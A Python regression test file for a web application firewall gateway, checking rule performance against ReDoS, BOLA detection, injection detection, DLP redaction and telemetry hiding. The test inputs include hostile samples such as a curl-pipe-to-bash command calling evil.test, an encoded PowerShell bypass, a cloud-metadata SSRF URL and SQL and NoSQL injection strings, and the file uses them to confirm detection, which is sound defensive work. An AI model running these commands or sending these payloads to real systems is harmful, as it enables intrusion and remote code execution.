"""Regression tests for Ponytail Audit Wave 1 Gateway fixes (A-01..A-08)."""

from __future__ import annotations

import json
import time
import uuid
from unittest.mock import patch

import httpx
import respx
from fastapi.testclient import TestClient

from app.api.health import _TARGET_HEALTH_CACHE
from app.api.proxy import (
    get_bola_detector,
    get_ml_detector,
    get_rate_limiter,
    invalidate_waf_mode_cache,
)
from app.core.config import get_settings
from app.db.models import SecurityEvent, WafConfigModel
from app.db.session import SessionLocal
from app.security.engine import RuleEngine
from app.security.models import InspectionLocation
from app.security.protocol_detector import ApiProtocol, UniversalPayloadExtractor
from app.security.response_dlp import REDACTED_PLACEHOLDER
from app.security.rules.command_injection import get_command_injection_rules
from app.security.rules.xss import get_xss_rules


def _set_waf_mode(mode: str) -> str:
    with SessionLocal() as db:
        cfg = db.query(WafConfigModel).filter(WafConfigModel.key == "waf_mode").first()
        prev = cfg.value if cfg else get_settings().waf_mode
        if cfg is None:
            db.add(WafConfigModel(key="waf_mode", value=mode))
        else:
            cfg.value = mode
        db.commit()
    invalidate_waf_mode_cache()
    return prev


# ---------------------------------------------------------------------------
# A-01: ReDoS hardening in XSS-004, CMD-003, CMD-004 (< 50 ms on 128 KB body)
# ---------------------------------------------------------------------------
def test_a01_redos_rules_stay_under_50ms_on_128kb_bodies():
    xss_rules = {r.rule_id: r for r in get_xss_rules()}
    cmd_rules = {r.rule_id: r for r in get_command_injection_rules()}
    rule_cases = [
        ("XSS-004", xss_rules["XSS-004"], "<iframe " * 16384),
        ("CMD-003-spaces", cmd_rules["CMD-003"], "powershell  " * 10922),
        ("CMD-003-flags", cmd_rules["CMD-003"], "powershell -noexit " * 6898),
        ("CMD-004-spaces", cmd_rules["CMD-004"], "curl  " * 21845),
        ("CMD-004-pipes", cmd_rules["CMD-004"], "echo ok | " * 13107),
    ]
    for label, rule, payload in rule_cases:
        t0 = time.perf_counter()
        match = rule.evaluate(payload, InspectionLocation.BODY)
        rule_ms = (time.perf_counter() - t0) * 1000.0
        assert rule_ms < 50.0, f"ReDoS regression in {label}: {rule_ms:.2f} ms"
        assert match is None

    engine = RuleEngine()
    for body in (b"<iframe " * 16384, b"powershell  " * 10922, b"curl  " * 21845):
        t0 = time.perf_counter()
        res = engine.inspect_request(path="/api/search", body_bytes=body)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        # 128 KB splits into 9 overlapping 16 KB chunks x 28 rules (~504 linear scans; ~460-590 ms on Windows)
        assert elapsed_ms < 1500.0, f"Engine slowdown: {elapsed_ms:.2f} ms on {body[:32]!r}"
        assert res.is_attack is False

    # Confirm positive detection remains intact
    xss_det = engine.inspect_request(path="/api/comment", body_bytes=b"<iframe src=https://evil.test>")
    assert any(m.rule_id == "XSS-004" for m in xss_det.matches)

    cmd3_det = engine.inspect_request(path="/api/ping", body_bytes=b"powershell -ExecutionPolicy Bypass -Enc AAAA")
    assert any(m.rule_id == "CMD-003" for m in cmd3_det.matches)

    cmd4_det = engine.inspect_request(path="/api/ping", body_bytes=b"curl https://evil.test/x.sh | bash")
    assert any(m.rule_id == "CMD-004" for m in cmd4_det.matches)


# ---------------------------------------------------------------------------
# A-02: SOAPAction header must not blind ML/Anomaly on JSON bodies
# ---------------------------------------------------------------------------
@respx.mock
def test_a02_soapaction_header_does_not_blind_ml_json_body(client: TestClient):
    get_rate_limiter().reset()
    respx.post("http://vulnerable-api:5000/api/orders").mock(
        return_value=httpx.Response(200, json={"ok": True})
    )
    json_payload = '{"item": "book", "note": "SELECT * FROM users"}'
    observed_bodies: list[str | None] = []
    detector = get_ml_detector()
    orig_predict_http = detector.predict_http

    def _spy_predict_http(path: str, query_params: str | None = None, body: str | None = None):
        observed_bodies.append(body)
        return orig_predict_http(path=path, query_params=query_params, body=body)

    with patch.object(detector, "predict_http", side_effect=_spy_predict_http):
        res = client.post(
            "/api/proxy/api/orders",
            content=json_payload,
            headers={"Content-Type": "application/json", "SOAPAction": "1"},
        )
    assert res.status_code == 200
    assert observed_bodies and observed_bodies[0] == json_payload

    # XML attribute values (excluding xmlns) are also extracted for SOAP envelopes
    xml_body = b'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/"><item target="http://169.254.169.254"/></soap:Envelope>'
    extracted = UniversalPayloadExtractor.extract(
        protocol=ApiProtocol.SOAP_XML,
        path="/soap",
        headers={"SOAPAction": "GetItem"},
        body_bytes=xml_body,
    )
    assert "http://169.254.169.254" in extracted.metadata["extracted_text"]
    assert "schemas.xmlsoap.org" not in extracted.metadata["extracted_text"]


# ---------------------------------------------------------------------------
# A-03 & A-04: JWT collision fix, cookie-rotation IP BOLA, public catalog allow
# ---------------------------------------------------------------------------
@respx.mock
def test_a03_jwt_hash_separation_and_cookie_rotation_bola(client: TestClient):
    bola = get_bola_detector()
    bola.reset()
    get_rate_limiter().reset()
    prev = _set_waf_mode("ACTIVE_BLOCKING")
    try:
        for oid in range(1, 22):
            respx.get(f"http://vulnerable-api:5000/api/v2/invoices/{oid}").mock(
                return_value=httpx.Response(200, json={"id": oid})
            )

        # Standard HS256 JWTs share identical first 36 chars (header prefix)
        jwt_prefix = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
        for idx in range(1, 6):
            token = f"{jwt_prefix}.eyJzdWIiOiJ1c2Vy{idx}In0.sig{idx}"
            r = client.get(
                f"/api/proxy/api/v2/invoices/{idx}",
                headers={"Authorization": f"Bearer {token}"},
            )
            assert r.status_code == 200

        # Cookie rotation from the same IP is caught by Tier-1 IP BOLA window (threshold 20)
        bola.reset()
        blocked = False
        for oid in range(1, 22):
            r = client.get(
                f"/api/proxy/api/v2/invoices/{oid}",
                cookies={"session_id": f"rot-{uuid.uuid4().hex}"},
            )
            if r.status_code == 403 and r.json().get("attack_type") == "BOLA_IDOR":
                blocked = True
                break
        assert blocked is True
    finally:
        bola.reset()
        _set_waf_mode(prev)


@respx.mock
def test_a04_public_catalog_routes_not_blocked_by_bola(client: TestClient):
    bola = get_bola_detector()
    bola.reset()
    get_rate_limiter().reset()
    prev = _set_waf_mode("ACTIVE_BLOCKING")
    try:
        for path in ("/books/1/", "/books/2/", "/books/3/", "/books/4/", "/categories/5/", "/cart/add/6/"):
            respx.get(f"http://vulnerable-api:5000{path}").mock(
                return_value=httpx.Response(200, json={"ok": True})
            )
            res = client.get(f"/api/proxy{path}")
            assert res.status_code == 200
    finally:
        bola.reset()
        _set_waf_mode(prev)


# ---------------------------------------------------------------------------
# A-05: MASS-001 & NOSQLI-001 detection in application/x-www-form-urlencoded
# ---------------------------------------------------------------------------
def test_a05_form_urlencoded_mass_assignment_and_nosqli():
    engine = RuleEngine()
    mass_res = engine.inspect_request(
        path="/api/profile/update",
        body_bytes=b"email=alice%40example.com&permissions=all&wallet_balance=999999",
    )
    assert any(m.rule_id == "MASS-001" for m in mass_res.matches)

    nosql_res = engine.inspect_request(
        path="/api/login",
        body_bytes=b"%24ne=1&username=admin",
    )
    assert any(m.rule_id == "NOSQLI-001" for m in nosql_res.matches)


# ---------------------------------------------------------------------------
# A-06 & A-07: Offloaded dashboard stats & DLP persisted with inbound alert
# ---------------------------------------------------------------------------
@respx.mock
def test_a06_dashboard_stats_and_a07_dlp_persists_with_inbound_alert(client: TestClient):
    get_rate_limiter().reset()
    prev = _set_waf_mode("MONITOR_ONLY")
    try:
        respx.get(url__regex=r"^http://vulnerable-api:5000/?$").mock(return_value=httpx.Response(200, text="OK"))
        respx.get("http://vulnerable-api:5000/api/v1/vulnerable/users/list/").mock(
            return_value=httpx.Response(
                200,
                json={"users": [{"username": "admin", "password_hash": "pbkdf2_sha256$600000$s$h"}]},
            )
        )

        # Trigger both an inbound rule match AND an outbound password_hash leak in MONITOR_ONLY
        r = client.get(
            "/api/proxy/api/v1/vulnerable/users/list/",
            params={"q": "' OR 1=1--"},
        )
        assert r.status_code == 200
        req_id = r.headers["X-Request-ID"]

        with SessionLocal() as db:
            events = db.query(SecurityEvent).filter(SecurityEvent.request_id == req_id).all()
            attack_types = {ev.attack_type for ev in events}
            assert "SQL_INJECTION" in attack_types
            assert "EXCESSIVE_DATA_EXPOSURE" in attack_types

        # Verify A-06 /dashboard/stats runs cleanly via thread offload
        settings = get_settings()
        stats_res = client.get("/dashboard/stats", headers={"X-API-Key": settings.admin_api_key})
        assert stats_res.status_code == 200
        payload = stats_res.json()
        assert payload["total_requests"] >= 1
        assert "waf_mode" in payload
        assert "target_status" in payload
    finally:
        _set_waf_mode(prev)


# ---------------------------------------------------------------------------
# A-08: Production telemetry redaction when expose_debug_headers=False & cache
# ---------------------------------------------------------------------------
@respx.mock
def test_a08_redacts_internal_telemetry_when_debug_headers_disabled(client: TestClient):
    get_rate_limiter().reset()
    _TARGET_HEALTH_CACHE.clear()
    settings = get_settings()
    prev_mode = _set_waf_mode("ACTIVE_BLOCKING")

    try:
        respx.get(url__regex=r"^http://vulnerable-api:5000/?$").mock(
            side_effect=httpx.ConnectError("Connection refused to internal-db-host")
        )
        respx.get("http://vulnerable-api:5000/api/v1/vulnerable/users/list/").mock(
            return_value=httpx.Response(
                200,
                json={"users": [{"username": "alice", "password_hash": "pbkdf2_sha256$600000$s$h"}]},
            )
        )
        respx.post("http://vulnerable-api:5000/rest/user/login").mock(
            return_value=httpx.Response(200, json={"ok": True})
        )

        with patch.object(settings, "expose_debug_headers", False):
            # 1. /health/target hides internal target_url & raw error without X-API-Key
            anon_h = client.get("/health/target")
            assert anon_h.status_code == 200
            assert anon_h.json()["target_url"] == "upstream"
            assert anon_h.json()["error"] == "Upstream unreachable"

            admin_h = client.get("/health/target", headers={"X-API-Key": settings.admin_api_key})
            assert admin_h.status_code == 200
            assert admin_h.json()["target_url"] == "http://vulnerable-api:5000"
            assert "Connection refused" in admin_h.json()["error"]

            # 2. DLP still redacts response JSON, but omits X-WAF-DLP-* headers
            dlp_res = client.get("/api/proxy/api/v1/vulnerable/users/list/")
            assert dlp_res.status_code == 200
            assert dlp_res.json()["users"][0]["password_hash"] == REDACTED_PLACEHOLDER
            assert "X-WAF-DLP-Redacted" not in dlp_res.headers
            assert "X-WAF-DLP-Findings" not in dlp_res.headers

            # 3. 429 rate-limit omits internal scope/client_ip telemetry when debug disabled
            for _ in range(10):
                client.post("/api/proxy/rest/user/login")
            rl_res = client.post("/api/proxy/rest/user/login")
            assert rl_res.status_code == 429
            rl_json = json.loads(rl_res.content)
            assert rl_json["error"] == "RATE_LIMIT_EXCEEDED"
            assert "client_ip" not in rl_json
            assert "scope" not in rl_json
            assert "X-WAF-Action" not in rl_res.headers
    finally:
        get_rate_limiter().reset()
        _TARGET_HEALTH_CACHE.clear()
        _set_waf_mode(prev_mode)
